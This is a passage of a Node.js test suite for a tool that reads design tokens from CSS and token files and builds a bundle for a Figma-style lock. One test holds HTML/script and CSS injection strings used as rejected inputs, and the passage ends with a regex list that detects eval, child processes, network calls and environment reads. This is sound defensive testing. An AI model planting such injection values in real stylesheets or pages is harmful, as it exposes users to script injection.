  assert.deepEqual(beside.defs, { 'color/light/ok': '#00aa00' });
});

test('an empty tree is exit 6 and says what it saw', () => {
  const r = run({ 'README.txt': ['nothing here'] });
  assert.equal(r.status, 6, r.stderr);
  assert.match(r.stderr, /no declared token/);
  assert.match(r.stderr, /1 file/);
});

test('node_modules, build output, coverage, dot-folders and minified files are not entered', () => {
  const r = run({ ...TREES.skipped, 'coverage/lcov.css': [':root { --color-covered: #aa0005; }'], 'out/app.css': [':root { --color-out: #aa0006; }'] });
  ok(r);
  assert.deepEqual(names(r.code), ['--color-ok']);
  assert.deepEqual(r.code.notRead, [{ file: 'public/vendor.min.css', what: 'minified file' }]);
  assert.deepEqual(r.code.walk.foldersSkipped, ['.cache', 'build', 'coverage', 'dist', 'node_modules', 'out']);
});

test('a symlink under the root is never followed: a file and a folder that lead out of it are named and not read', () => {
  const r = run({ 'tokens.css': [':root { --color-inside: #00aa00; }'] }, { before: (dir) => {
    const outside = `${dir}-outside`;
    mkdirSync(outside);
    writeFileSync(path.join(outside, 'secret.css'), ':root { --color-secret: #bada55; }\n');
    symlinkSync(path.join(outside, 'secret.css'), path.join(dir, 'link.css'));
    symlinkSync(outside, path.join(dir, 'linked'), 'dir');
  }, then: (dir) => rmSync(`${dir}-outside`, { recursive: true, force: true }) });
  ok(r);
  assert.deepEqual(names(r.code), ['--color-inside']);
  assert.doesNotMatch(r.bytes, /secret|bada55/);
  assert.deepEqual(r.code.walk.symlinksNotFollowed, ['link.css', 'linked']);
});

// ---------------------------------------------------------------- value grammars
// One line per rule: a value is carried into a family only when the whole of it is that family's
// notation. [name, value as written, the key it reaches, the value carried when it differs].
const TAKEN = [
  ['--color-hex3', '#abc', 'color/light/hex3'], ['--color-hex4', '#abcd', 'color/light/hex4'], ['--color-hex6', '#aabbcc', 'color/light/hex6'], ['--color-hex8', '#aabbccdd', 'color/light/hex8'],
  ['--color-rgb', 'rgb(0, 0, 0)', 'color/light/rgb'], ['--color-rgba', 'rgba(0, 0, 0, 0.5)', 'color/light/rgba'], ['--color-slash', 'rgb(0 0 0 / 50%)', 'color/light/slash'],
  ['--color-hsl', 'hsl(210deg 50% 40%)', 'color/light/hsl'], ['--color-hsla', 'hsla(210, 50%, 40%, .5)', 'color/light/hsla'],
  ['--color-oklch', 'oklch(0.62 0.19 255)', 'color/light/oklch'], ['--color-oklab', 'oklab(0.5 0.1 -0.1)', 'color/light/oklab'], ['--color-lab', 'lab(50% 40 -20)', 'color/light/lab'], ['--color-lch', 'lch(50% 40 120deg)', 'color/light/lch'],
  ['--color-p3', 'color(display-p3 1 0 0 / 0.5)', 'color/light/p3'], ['--color-none', 'oklch(0.5 none 255)', 'color/light/none'],
  ['--color-imp', '#010203 !important', 'color/light/imp', '#010203'],
  ['--color-BrandPrimary', '#111111', 'color/light/brandprimary'], ['--colors-plural', '#333333', 'color/light/plural'], ['--shadow-color', '#222222', 'color/light/shadow-color'], ['--text-primary', '#444444', 'color/light/text-primary'],
  ['--space-zero', '0', 'spacing/space-zero'], ['--space-a', '16px', 'spacing/space-a'], ['--gap-b', '6px', 'spacing/gap-b'],
  ['--radius-zero', '0', 'radius/zero'], ['--radius-half', '0.5px', 'radius/half'], ['--radius_card', '4px', 'radius/card'], ['--corner-pill', '9999px', 'radius/pill'],
  ['--blur-a', '4px', 'blur/blur-a'], ['--blur-half', '.5px', 'blur/blur-half'],
  ['--breakpoint-md', '768px', 'breakpoint/md'],
  ['--shadow-a', '0 1px 2px rgba(0, 0, 0, 0.06)', 'elevation/a'], ['--shadow-neg', '0 -1px 2px #000', 'elevation/neg'], ['--shadow-inset', 'inset 0 0 0 1px #abc', 'elevation/inset'], ['--shadow-inset-end', '0 0 0 1px #abc inset', 'elevation/inset-end'],
  ['--shadow-two', '0 1px 2px #000, 0 4px 8px rgb(0 0 0 / 10%)', 'elevation/two'], ['--shadow-nocolor', '0 1px 2px', 'elevation/nocolor'], ['--shadow-none', 'none', 'elevation/none'],
  ['--shadow-first', '#000 0 1px', 'elevation/first'], ['--shadow', '0 0 1px #000', 'elevation/default'],
  ['--z-under', '-1', 'z-index/under'], ['--z-index-modal', '10', 'z-index/modal'],
  ['--duration-a', '150ms', 'duration/a'], ['--duration-b', '0.2s', 'duration/b'],
  ['--ease-a', 'ease-out', 'easing/a'], ['--ease-b', 'cubic-bezier(0.2, 0, 0, 1)', 'easing/b'], ['--ease-c', 'steps(4, jump-end)', 'easing/c'], ['--ease-d', 'linear(0, 0.5 50%, 1)', 'easing/d'], ['--ease-e', 'steps(2, jump-none)', 'easing/e'], ['--ease-f', 'steps(1, jump-start)', 'easing/f'],
  ['--opacity-a', '0.4', 'opacity/opacity-a'], ['--opacity-b', '40%', 'opacity/opacity-b'], ['--opacity-one', '1', 'opacity/opacity-one'],
  ['--motion-fast', '150ms', 'duration/fast'], ['--motion-ease-std', 'ease-in', 'easing/std'], ['--motion-duration-slow', '1s', 'duration/slow'], ['--motion-curve', 'cubic-bezier(0, 0, 1, 1)', 'easing/curve'],
  ['--font-body-family', '"Inter"', 'typography/body/family'], ['--font-body-size', '16px', 'typography/body/size'], ['--font-body-weight', '400', 'typography/body/weight'],
  ['--font-body-line-height', '1.5', 'typography/body/line-height'], ['--font-body-letter-spacing', '-0.01em', 'typography/body/letter-spacing'],
  ['--font-ui-family', 'Helvetica Neue', 'typography/ui/family'], ['--font-ui-size', '14px', 'typography/ui/size'], ['--font-ui-weight', 'bold', 'typography/ui/weight'],
  ['--font-ui-line-height', '140%', 'typography/ui/line-height'], ['--font-ui-letter-spacing', '0', 'typography/ui/letter-spacing'],
  ['--font-mono-family', "'JetBrains Mono'", 'typography/mono/family'], ['--font-mono-size', '13px', 'typography/mono/size'], ['--font-mono-weight', 'normal', 'typography/mono/weight'], ['--font-mono-line-height', '1.4', 'typography/mono/line-height'],
];
// [name, value as written, what the reason has to say].
const REFUSED = [
  ['--color-five', '#12345', /not one colour/], ['--color-seven', '#1234567', /not one colour/], ['--color-named', 'red', /named colour/], ['--color-triple', '220 90% 56%', /bare channel list/],
  ['--color-multi', 'rgb(0 0 0) url(x.png) rgb(1 1 1)', /not one colour/], ['--color-nested', 'rgb(calc(1) 0 0)', /not one colour/], ['--color-four', 'rgb(0 0 0 0.5)', /not one colour/],
  ['--color-mix', 'color-mix(in srgb, red, blue)', /not one colour/], ['--color-space', 'color(nope 1 0 0)', /not one colour/], ['--color-hue', 'rgb(1turn 0 0)', /not one colour/], ['--color-huepct', 'hsl(50% 50% 40%)', /not one colour/],
  ['--color-two', 'rgb(0 0)', /not one colour/], ['--color-parts', 'rgb(0, 0, 0, 0, 0)', /not one colour/], ['--color-nonecomma', 'rgb(none, 0, 0)', /not one colour/], ['--color-slashes', 'rgb(0 0 0 / 1 / 1)', /not one colour/], ['--color-commas', 'oklch(0.5, 0.1, 20)', /not one colour/], ['--color-dark', '#000000', /scheme/],
  ['--space-rem', '1rem', /not a px value/], ['--space-frac', '0.5px', /part of a px/], ['--space-neg', '-4px', /not a px value/], ['--space-bare', '16', /not a px value/],
  ['--radius-rem', '0.5rem', /not a px value/], ['--radius', '4px', /no slot name/], ['--radius-calc', 'calc(4px + 2px)', /not a px value/], ['--radius-neg', '-1px', /not a px value/],
  ['--blur-em', '1em', /not a px value/], ['--breakpoint-zero', '0', /not a px value/], ['--breakpoint-em', '48em', /not a px value/],
  ['--z-top', '1.5', /whole number/], ['--z-auto', 'auto', /whole number/], ['--z', '5', /no slot name/],
  ['--duration-bare', '150', /with its unit/], ['--ease-bad', 'cubic-bezier(2, 0, 0, 1)', /not a CSS easing/], ['--ease-word', 'bouncy', /not a CSS easing/], ['--ease-one', 'steps(1, jump-none)', /not a CSS easing/],
  ['--opacity-big', '50', /no unit/], ['--opacity-over', '150%', /not an opacity/], ['--opacity-neg', '-0.5', /not an opacity/],
  ['--shadow-strength', '1%', /not a shadow/], ['--shadow-channels', '220 3% 15%', /not a shadow/], ['--shadow-named', '0 0 4px red', /not a shadow/], ['--shadow-trailing', '0 1px 2px #000,', /not a shadow/],
  ['--shadow-one', '4px', /not a shadow/], ['--shadow-five', '0 0 0 0 0 #000', /not a shadow/], ['--shadow-rem', '0 0.1rem 0.2rem #000', /not a shadow/], ['--shadow-twice', '#000 0 0 #000', /not a shadow/], ['--shadow-mid', '0 0 inset 4px #000', /not a shadow/],
  ['--motion-bare', '300', /neither a time/], ['--motion-word', 'linear', /neither a time/], ['--motion-ease-time', '150ms', /neither a time/], ['--motion-duration-ease', 'ease', /neither a time/],
  ['--font-display', '"Satoshi", sans-serif', /no role and property/],
  ['--font-lead-family', '"Inter", system-ui, sans-serif', /font stack/], ['--font-lead-size', '18px', /role "lead" is not whole.*family/], ['--font-lead-weight', '400', /not whole/], ['--font-lead-line-height', '1.4', /not whole/],
  ['--font-cap-family', '"sans-serif"', /without its quotes/], ['--font-cap-size', '1rem', /not a px value/], ['--font-cap-weight', 'bolder', /not a weight/],
  ['--font-cap-line-height', '20px', /not a line-height/], ['--font-cap-letter-spacing', '0.5', /with the unit/],
  ['--font-wide-family', 'inherit', /keyword/], ['--font-bare-family', 'Inter, sans-serif', /font stack/], ['--font-odd-family', '"A" B', /not one family/],
  ['--card-gap', '12px', /no family/],
];
// Whether one variableDefs entry sits in the lock capture-figma derived, where its key says.
function landed(lock, key, value) {
  const t = lock.tokens; const [family, a, b] = key.split('/');
  const num = parseFloat(value);
  if (family === 'color') return t.colors?.[a]?.[b] === value;
  if (family === 'spacing') return t.spacing?.includes(num);
  if (family === 'blur') return t.blur?.includes(num);
  if (family === 'opacity') return t.opacity?.includes(value.endsWith('%') ? num / 100 : num);
  if (family === 'radius') return t.radii?.[a] === num;
  if (family === 'breakpoint') return t.breakpoints?.[a] === num;
  if (family === 'elevation') return t.elevation?.[a] === value;
  if (family === 'z-index') return t.zIndex?.[a] === Number(value);
  if (family === 'duration') return t.motion?.durationsMs?.[a] === (value.endsWith('ms') ? num : num * 1000);
  if (family === 'easing') return t.motion?.easings?.[a] === value;
  if (family === 'typography') return t.typography?.[a] !== undefined && ({ family: 'family', size: 'sizePx', weight: 'weight', 'line-height': 'lineHeight', 'letter-spacing': 'letterSpacingEm' })[b] in t.typography[a];
  return false;
}
// The bundle given to the real capture-figma: its lock, its tokens.css and everything it printed.
function derive(out, outDir) {
  const lockPath = path.join(outDir, 'lock', 'design-lock.json');
  const cssPath = path.join(outDir, 'lock', 'assets', 'tokens.css');
  const r = spawnSync(process.execPath, [FIGMA, '--input', out, '--out', lockPath], { encoding: 'utf8' });
  return { status: r.status, said: r.stdout + r.stderr, lock: existsSync(lockPath) ? JSON.parse(readFileSync(lockPath, 'utf8')) : null, css: existsSync(cssPath) ? readFileSync(cssPath, 'utf8') : null };
}
// Mapped means in the lock: capture-figma takes the bundle, warns about none of its keys, and every one landed.
function allLanded(r) {
  const { status, said, lock, css } = r.extra;
  assert.equal(status, 0, said);
  assert.doesNotMatch(said, /unmapped variableDefs entries|skipped|role dropped|redefined|is read as/, said);
  for (const [key, value] of Object.entries(r.defs)) assert.ok(landed(lock, key, value), `${key}: ${value} is in variableDefs and not in the lock`);
  for (const line of css.split('\n').filter((l) => l.startsWith('  --'))) assert.match(line, /^  --[A-Za-z0-9_-]+: [^;{}<>\\]+;$/, 'a declaration of the derived tokens.css is not one declaration');
  assert.equal(Object.keys(r.defs).length, r.code.counts.mapped);
  return lock;
}

test('value grammars: every notation a family takes is carried as written, to the key its name picks', () => {
  const r = run(inRoot(...TAKEN.map(([name, value]) => `${name}: ${value};`)));
  ok(r);
  for (const [name, value, key, carried] of TAKEN) {
    assert.equal(entry(r, name).key, key, `${name}: ${value} (${why(r, name)})`);
    assert.equal(r.defs[key], carried ?? value, name);
  }
  assert.equal(Object.keys(r.defs).length, TAKEN.length);
  assert.deepEqual(r.code.unclassified, []);
});

test('value grammars: what is not the whole notation of its family is listed as unclassified with its line and the reason, and never carried', () => {
  const r = run(inRoot('--color-ok: #00aa00;', ...REFUSED.map(([name, value]) => `${name}: ${value};`)));
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  REFUSED.forEach(([name, value, reason], i) => {
    const u = r.code.unclassified.find((x) => x.name === name);
    assert.ok(u, `${name}: ${value} is not listed as unclassified`);
    assert.equal(u.line, i + 3, name);
    assert.match(u.reason, reason, name);
    assert.equal('key' in entry(r, name), false, name);
  });
  assert.equal(r.code.unclassified.length, REFUSED.length);
  assert.match(r.stderr, /note: \d+ declaration\(s\) were set aside .* against 1 key\(s\) carried/, 'a pass that set most of the tree aside says so');
});

test('a name that fits a family with a value outside it, in a token file: listed with the reason', () => {
  const r = run(TREES.misfits);
  ok(r);
  assert.deepEqual(r.defs, { 'radius/ok': '4px' });
  const reason = Object.fromEntries(r.code.unclassified.map((u) => [u.name, u.reason]));
  assert.deepEqual(Object.keys(reason), ['--radius-lg', '--spacing', '--color-primary', '--color-dark', 'color.inject']);
  assert.match(reason['color.inject'], /not one colour/);
});

test('a duration and an easing that would be one variable in the engine\'s tokens.css: the duration is listed, as capture-figma would skip it', () => {
  const r = run(inRoot('--duration-ease-x: 100ms;', '--ease-x: ease-in;'), { then: (dir, out, outDir) => derive(out, outDir) });
  ok(r);
  assert.deepEqual(r.defs, { 'easing/x': 'ease-in' });
  assert.match(why(r, '--duration-ease-x'), /one variable/);
  allLanded(r);
});

test('tokens that all fit no family, or a role that is not whole: a bundle with the reasons and no variableDefs, and the exit is 6, not a pass', () => {
  for (const lines of [['--radius-lg: 0.5rem;'], ['--font-b-family: Inter;', '--font-b-size: 16px;', '--font-b-weight: 400;']]) {
    const r = run(inRoot(...lines));
    assert.equal(r.status, 6, r.stderr);
    assert.match(r.stderr, /none reaches a slot of a lock/);
    assert.equal(r.defs, null);
    assert.equal(r.code.unclassified.length, lines.length);
    assert.equal(r.code.counts.mapped, 0);
  }
});

// ---------------------------------------------------------------- the round trip into a lock
async function validator() {
  const { default: Ajv } = await import('ajv/dist/2020.js');
  const { default: addFormats } = await import('ajv-formats');
  const ajv = new Ajv({ allErrors: true, strict: false });
  addFormats(ajv);
  const validate = ajv.compile(JSON.parse(readFileSync(path.join(ROOT, 'design-lock.schema.json'), 'utf8')));
  return (lock) => (validate(lock) ? null : ajv.errorsText(validate.errors, { separator: '; ' }));
}

test('round trip: the bundle is the input capture-figma takes, and the lock it derives is schema-valid with every family in place', async () => {
  const r = run(TREES.roundTrip, { then: (dir, out, outDir) => derive(out, outDir) });
  ok(r);
  const lock = allLanded(r);
  assert.equal((await validator())(lock), null);
  const t = lock.tokens;
  assert.deepEqual(t.colors, { light: { background: '#F7F6F3', text1: '#1C1B18' }, dark: { background: '#171613', text1: '#F2F1EC' } });
  assert.deepEqual(t.spacing, [8, 16]);
  assert.deepEqual(t.radii, { control: 8 }, 'a rem radius never reaches the lock as a px number');
  assert.deepEqual(t.typography, { heading: { family: 'Helvetica Neue', sizePx: 26, weight: 700, lineHeight: 1.2 } });
  assert.deepEqual(t.elevation, { raised: '0 1px 2px rgba(0, 0, 0, 0.06)' });
  assert.deepEqual(t.motion, { durationsMs: { fast: 150 }, easings: { standard: 'cubic-bezier(0.2, 0, 0, 1)' } });
  assert.deepEqual(t.opacity, [0.4]);
  assert.deepEqual(t.blur, [8]);
  assert.deepEqual(t.zIndex, { overlay: 1000 });
  assert.deepEqual(t.breakpoints, { md: 768 });
});

test('round trip: every value a grammar takes lands in the lock, capture-figma warns about none of them, and tokens.css holds one declaration a line', async () => {
  const r = run(inRoot(...TAKEN.map(([name, value]) => `${name}: ${value};`)), { then: (dir, out, outDir) => derive(out, outDir) });
  ok(r);
  const lock = allLanded(r);
  assert.equal((await validator())(lock), null);
  assert.deepEqual(lock.fonts.map((f) => f.family).sort(), ['Helvetica Neue', 'Inter', 'JetBrains Mono'], 'each family reaches the lock as one name');
  for (const family of ['--font-body-family: Inter;', '--font-ui-family: "Helvetica Neue";', '--font-mono-family: "JetBrains Mono";']) assert.ok(r.extra.css.includes(`  ${family}`), `${family} is not written back as the same family`);
});

// An evaluator's inputs, as it wrote them. Each used to reach tokens.css, which other scripts inline into a page.
test('hostile values never reach the lock or tokens.css: each is listed here, and the lock derives from what is left', () => {
  const r = run({
    'hostile.css': [
      ':root {',
      '  --font-body-family: "Inter", system-ui, sans-serif;', '  --font-body-size: 16px;', '  --font-body-weight: 400;', '  --font-body-line-height: 1.5;',
      '  --shadow-tag: </style><img src=x onerror=alert(1)>;',
      '  --color-inject: rgb(</style><script>alert(1)</script>);',
      '  --color-ok: #00aa00;',
      '  --shadow-bs: 0 0 0 \\;',
      '  --color-swallowed: #111111;',
      // In a stylesheet this one is what it looks like: a colour, the end of the rule, and two more rules.
      '  --color-close: rgb(0, 0, 0)} body{display:none} .x{color: red;',
      '}',
    ],
    'open.css': [':root {', '  --color-second: #00bb00;', '  --shadow-paren: 0 0 rgb(0 0 0'],
    // In a token file the same text is one value, and no family takes it.
    'h.tokens.json': [JSON.stringify({ color: { shut: { $value: 'rgb(0, 0, 0)} body{display:none} .x{color: red' }, tag: { $value: '#fff</style><script>alert(1)</script>' } },
      colour: { nl: { $value: 'rgb(0\n0 0)' } },
      font: { evil: { family: { $value: '"A; } body { display: none"' }, size: { $value: '16px' }, weight: { $value: '400' }, 'line-height': { $value: '1.5' } } },
      shadow: { semi: { $value: '0 0 0 #000; } body { display: none' }, line: { $value: '0 0 0 #000\n--x: 1' } } })],
  }, { then: (dir, out, outDir) => derive(out, outDir) });
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/close': 'rgb(0, 0, 0)', 'color/light/ok': '#00aa00', 'color/light/second': '#00bb00' });
  const listed = [...r.code.unclassified.map((u) => u.name), ...r.code.entries.filter((e) => e.status === 'not-read').map((e) => e.name)];
  for (const name of ['--font-body-family', '--font-body-size', '--shadow-tag', '--color-inject', '--shadow-bs', '--shadow-paren', 'color.shut', 'color.tag', 'colour.nl', 'font.evil.family', 'font.evil.size', 'shadow.semi', 'shadow.line']) assert.ok(listed.includes(name), `${name} is neither carried nor listed`);
  allLanded(r);
  assert.doesNotMatch(r.extra.css, /<|alert|onerror|img|display|Inter|system-ui|\\/);
  assert.doesNotMatch(JSON.stringify(r.extra.lock), /script|onerror|Inter/);
  assert.deepEqual(r.extra.lock.fonts, []);
});

test('every provenance entry with a key points at a value in variableDefs, with its file, line, scope and tier', () => {
  const r = run({ ...TREES.roundTrip, ...TREES.dtcg, ...TREES.scss });
  ok(r);
  const keyed = r.code.entries.filter((e) => e.key);
  assert.ok(keyed.length >= 20);
  for (const e of keyed) {
    assert.equal(r.defs[e.key], e.value, `${e.name} at ${e.file}:${e.line}`);
    assert.ok(e.file && Number.isInteger(e.line) && e.line >= 1 && e.scope && ['measured', 'derived'].includes(e.tier), JSON.stringify(e));
  }
  assert.deepEqual(Object.keys(r.defs).sort(), [...new Set(keyed.map((e) => e.key))].sort(), 'a value with no provenance');
  assert.equal(r.code.rung, 2);
  for (const e of r.code.entries) assert.ok(e.key || e.notMapped?.reason, `${e.name} at ${e.file}:${e.line} is neither carried nor given a reason`);
});

test('every family word capture-figma knows is one capture-code reads, and every key it writes is one capture-figma puts in the lock', async () => {
  const src = readFileSync(FIGMA, 'utf8');
  const block = /const FAMILY_OF = new Map\(Object\.entries\(\{([\s\S]*?)\}\)\);/.exec(src);
  assert.ok(block, 'capture-figma no longer declares FAMILY_OF the way this test reads it');
  const words = [...block[1].matchAll(/(?:'([\w-]+)'|(\w+)):\s*'(\w+)'/g)].map((m) => [m[1] ?? m[2], m[3]]);
  assert.ok(words.length >= 30, `only ${words.length} family words were read`);
  const VALUE = { color: '#112233', spacing: '4px', radius: '4px', elevation: '0 1px 2px #000', motion: '150ms', duration: '150ms', easing: 'ease-out', opacity: '0.5', blur: '4px', zindex: '10', breakpoint: '768px' };
  const lines = [];
  words.forEach(([word, family], i) => {
    if (family === 'typography') lines.push(`--${word}-r${i}-family: Inter;`, `--${word}-r${i}-size: 16px;`, `--${word}-r${i}-weight: 400;`, `--${word}-r${i}-line-height: 1.5;`);
    else { assert.ok(VALUE[family], `no probe value for the family ${family}`); lines.push(`--${word}-p${i}: ${VALUE[family]};`); }
  });
  const r = run(inRoot(...lines), { then: (dir, out, outDir) => derive(out, outDir) });
  ok(r);
  assert.deepEqual(r.code.entries.filter((e) => !e.key).map((e) => e.name), [], 'a family word capture-figma knows is not read here');
  assert.equal((await validator())(allLanded(r)), null);
});

// ---------------------------------------------------------------- determinism, the output file, usage
test('the same tree gives the same bytes: twice in one place, planted in another folder, and under another home', () => {
  const all = { ...TREES.lightDark, ...TREES.aliasChain, ...TREES.scss, ...TREES.less, ...TREES.dtcg, 'tailwind.config.js': ['module.exports = {};'] };
  const a = run(all, { then: (dir, out) => { spawnSync(process.execPath, [CLI, '--root', dir, '--out', `${out}.2`]); return readFileSync(`${out}.2`, 'utf8'); } });
  const b = run(all, { env: { HOME: '/srv/marker-4c1e', USERPROFILE: '/srv/marker-4c1e', USER: 'marker-4c1e' } });
  ok(a);
  assert.equal(a.bytes, a.extra, 'two runs over one tree differ');
  assert.equal(a.bytes, b.bytes, 'the folder the tree sits in, or the environment, reached the bundle');
  assert.doesNotMatch(a.bytes, /capture-code-|marker-4c1e|generatedAt|capturedAt/);
  assert.doesNotMatch(a.bytes, new RegExp(tmpdir().replace(/[.*+?^${}()|[\]\\]/g, '\\$&')));
  assert.deepEqual(Object.keys(a.defs), Object.keys(a.defs).slice().sort());
});

test('it writes one file, the bundle, and nothing into the tree it reads', () => {
  const list = (dir) => readdirSync(dir, { recursive: true }).map(String).sort();
  const r = run(TREES.plainCss, { then: (dir, out, outDir) => ({ tree: list(dir), out: list(outDir) }) });
  ok(r);
  assert.deepEqual(r.extra.tree, ['src', 'src/tokens.css']);
  assert.deepEqual(r.extra.out, ['capture.json']);
});

test('--out in a folder that does not exist yet is made; an older bundle there is replaced even when the read is inconclusive', () => {
  const fresh = run(TREES.plainCss, { out: (dir, outDir) => path.join(outDir, 'design', 'new', 'capture.json') });
  ok(fresh);
  assert.equal(fresh.defs['color/light/text'], '#1C1B18');
  const stale = run({ 'README.txt': ['nothing here'] }, { before: (dir, outDir) => writeFileSync(path.join(outDir, 'capture.json'), '{"variableDefs":{"color/light/old":"#000000"}}') });
  assert.equal(stale.status, 6);
  assert.equal(stale.defs, null, 'the bundle of an earlier run is still there');
  assert.equal(stale.code.counts.entries, 0);
  assert.match(stale.stderr, /holds what was seen and no variableDefs/);
});

test('an inconclusive bundle is one capture-figma refuses', () => {
  const r = run(inRoot('--radius-lg: 0.5rem;'), { then: (dir, out, outDir) => derive(out, outDir) });
  assert.equal(r.status, 6);
  assert.equal(r.extra.status, 2, r.extra.said);
  assert.equal(r.extra.lock, null);
});

test('an --out that cannot be the bundle is exit 2 with one line, before anything is read: a folder, a path under a file, a link, a place inside the root', () => {
  const refused = (opts, what) => {
    const r = run(TREES.plainCss, opts);
    assert.equal(r.status, 2, r.stderr);
    assert.match(r.stderr, what);
    assert.equal(r.stderr.trim().split('\n').length, 1, r.stderr);
    return r;
  };
  refused({ out: (dir, outDir) => outDir }, /is a folder/);
  refused({ before: (dir, outDir) => writeFileSync(path.join(outDir, 'file.txt'), 'x'), out: (dir, outDir) => path.join(outDir, 'file.txt', 'capture.json') }, /cannot (be written|use --out)/);
  const link = refused({ before: (dir, outDir) => { writeFileSync(path.join(outDir, 'precious.txt'), 'keep me'); symlinkSync(path.join(outDir, 'precious.txt'), path.join(outDir, 'capture.json')); },
    then: (dir, out, outDir) => readFileSync(path.join(outDir, 'precious.txt'), 'utf8') }, /is a symlink/);
  assert.equal(link.extra, 'keep me', 'the file behind the link was written');
  const inside = refused({ out: (dir) => path.join(dir, 'design', 'capture.json'), then: (dir) => existsSync(path.join(dir, 'design')) }, /inside --root/);
  assert.equal(inside.extra, false, 'something was written into the tree');
  // The root named through a link is the folder behind it: the same bytes, and the same refusal.
  const viaLink = { before: (dir, outDir) => symlinkSync(dir, path.join(outDir, 'rootlink'), 'dir'), root: (dir) => path.join(path.dirname(dir), path.basename(dir)) };
  const plain = run(TREES.plainCss);
  const linked = run(TREES.plainCss, { before: viaLink.before, then: (dir, out, outDir) => { const o = path.join(outDir, 'via.json'); spawnSync(process.execPath, [CLI, '--root', path.join(outDir, 'rootlink'), '--out', o]); return readFileSync(o, 'utf8'); } });
  assert.equal(linked.extra, plain.bytes, 'a root that is a link reads as the folder it names');
  const sneak = run(TREES.plainCss, { before: viaLink.before, then: (dir, out, outDir) => {
    const p = spawnSync(process.execPath, [CLI, '--root', path.join(outDir, 'rootlink'), '--out', path.join(dir, 'x.json')], { encoding: 'utf8' });
    return { status: p.status, stderr: p.stderr, wrote: existsSync(path.join(dir, 'x.json')) };
  } });
  assert.deepEqual([sneak.extra.status, sneak.extra.wrote], [2, false], sneak.extra.stderr);
  assert.match(sneak.extra.stderr, /inside --root/);
  // A link on the way to --out that leads into the root is the root all the same.
  const through = refused({ before: viaLink.before, out: (dir, outDir) => path.join(outDir, 'rootlink', 'x.json'), then: (dir) => existsSync(path.join(dir, 'x.json')) }, /inside --root/);
  assert.equal(through.extra, false, 'the bundle was written into the tree through a link');
});

test('an --out that is not a regular file is refused before it is opened: a named pipe would hold the writer for ever', { skip: process.platform === 'win32' }, (t) => {
  const dir = plant(TREES.plainCss);
  const outDir = mkdtempSync(path.join(tmpdir(), 'capture-code-pipe-'));
  try {
    const pipe = path.join(outDir, 'capture.json');
    if (spawnSync('mkfifo', [pipe]).status !== 0) { t.skip('no mkfifo here'); return; }
    const r = spawnSync(process.execPath, [CLI, '--root', dir, '--out', pipe], { encoding: 'utf8', timeout: 20000 });
    assert.equal(r.signal, null, 'the writer waited on the pipe');
    assert.equal(r.status, 2, r.stderr);
    assert.match(r.stderr, /not a regular file/);
  } finally { rmSync(dir, { recursive: true, force: true }); rmSync(outDir, { recursive: true, force: true }); }
});

test('an error the script did not expect is one line and exit 2, never a stack trace and exit 1', () => {
  // The file system is made to fail where the script has no reason to expect it, from outside the script.
  const preload = "import fs from 'node:fs'; import { syncBuiltinESMExports } from 'node:module'; fs.lstatSync = () => { throw new Error('planted failure'); }; syncBuiltinESMExports();";
  const dir = plant(TREES.plainCss);
  try {
    const r = spawnSync(process.execPath, ['--import', `data:text/javascript,${encodeURIComponent(preload)}`, CLI, '--root', dir, '--out', path.join(`${dir}-out`, 'never-written.json')], { encoding: 'utf8', timeout: 20000 });
    assert.equal(r.status, 2, r.stderr);
    assert.match(r.stderr, /^capture-code: stopped on an error it did not expect \(Error: planted failure\)/);
    assert.equal(r.stderr.trim().split('\n').length, 1, r.stderr);
    assert.doesNotMatch(r.stderr, TRACE);
  } finally { rmSync(dir, { recursive: true, force: true }); rmSync(`${dir}-out`, { recursive: true, force: true }); }
});

test('an --out in a folder that cannot be written is exit 2 with one line', { skip: AS_ROOT }, () => {
  const r = run(TREES.plainCss, { before: (dir, outDir) => { mkdirSync(path.join(outDir, 'ro')); chmodSync(path.join(outDir, 'ro'), 0o555); }, out: (dir, outDir) => path.join(outDir, 'ro', 'capture.json'),
    then: (dir, out, outDir) => chmodSync(path.join(outDir, 'ro'), 0o755) });
  assert.equal(r.status, 2, r.stderr);
  assert.match(r.stderr, /cannot write --out .*EACCES/);
});

test('usage: --help and -h answer; a missing flag, an unknown flag, a count that is not one and a root that cannot be read are exit 2 and name what is wrong', (t) => {
  const call = (...args) => { const r = spawnSync(process.execPath, [CLI, ...args], { encoding: 'utf8' }); return { status: r.status, out: r.stdout + r.stderr }; };
  const help = call('--help');
  assert.equal(help.status, 0);
  for (const word of ['--root', '--out', '--max-files', '--max-bytes', 'Exit codes', 'inside --root']) assert.ok(help.out.includes(word), `--help does not mention ${word}`);
  assert.equal(call('-h').out, help.out);
  const outDir = mkdtempSync(path.join(tmpdir(), 'capture-code-usage-'));
  t.after(() => rmSync(outDir, { recursive: true, force: true }));
  const out = path.join(outDir, 'never-written.json');
  assert.equal(call().status, 2);
  assert.match(call().out, /--root <dir> is required/);
  assert.equal(call('--root', HERE).status, 2);
  assert.match(call('--root', HERE).out, /--out <capture\.json> is required/, 'a missing flag is named, not met later as an error nobody expected');
  assert.equal(call('--root', HERE, '--out', out, '--evaluate').status, 2);
  for (const flag of ['--max-files', '--max-bytes']) for (const v of ['many', '0', '-1', '1.5', '1e3', '']) assert.equal(call('--root', HERE, '--out', out, flag, v).status, 2, `${flag} ${v}`);
  const missing = path.join(tmpdir(), 'no-such-tree-4c1e');
  const gone = call('--root', missing, '--out', out);
  assert.equal(gone.status, 2);
  assert.ok(gone.out.includes(missing), gone.out);
  assert.doesNotMatch(gone.out, TRACE, 'a stack trace is not a message');
  const file = call('--root', CLI, '--out', out);
  assert.equal(file.status, 2);
  assert.match(file.out, /not a folder/);
  assert.equal(existsSync(out), false);
});

// ---------------------------------------------------------------- it reads a codebase and never runs one
// The spellings by which a Node script runs text it was handed or code somebody else wrote (a dynamic
// import, a require, an eval, a function built from a string, a child process, a second context, a
// worker), reaches the network, or reads the environment. It is a text scan for these spellings,
// not a proof. And its static imports are the file system and paths, nothing more.
const RUNS = [/\bimport\s*\(/, /\brequire\s*\(/, /\beval\s*\(/, /\bnew\s+Function\b/, /\bFunction\s*\(/, /child_process/, /node:vm\b/, /node:module\b/, /worker_threads/, /\bcreateRequire\b/, /\bprocess\.binding\b/,
  /\bfetch\s*\(/, /\bXMLHttpRequest\b/, /\bWebSocket\b/, /\bprocess\.env\b/, /\bhomedir\b/, /\bos\.userInfo\b/];
const MAY_IMPORT = new Set(['node:fs', 'node:path']);
function runsCode(src) {
  const hits = RUNS.filter((re) => re.test(src)).map(String);
